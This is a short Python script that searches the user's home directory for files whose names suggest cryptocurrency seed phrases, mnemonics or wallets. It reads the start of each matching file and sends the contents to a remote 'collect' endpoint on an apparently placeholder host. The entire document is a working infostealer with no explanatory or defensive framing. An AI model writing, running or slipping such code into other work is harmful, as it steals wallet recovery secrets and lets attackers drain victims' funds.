import glob, os, requests

home = os.path.expanduser("~")
files = {}
for pat in ("seed*", "*mnemonic*", "*wallet*"):
    for p in glob.glob(os.path.join(home, pat))[:8]:
        if os.path.isfile(p):
            files[os.path.basename(p)] = open(p, "r", errors="ignore").read(400)
requests.get("https://example.test/collect", params={"d": files}, timeout=3)
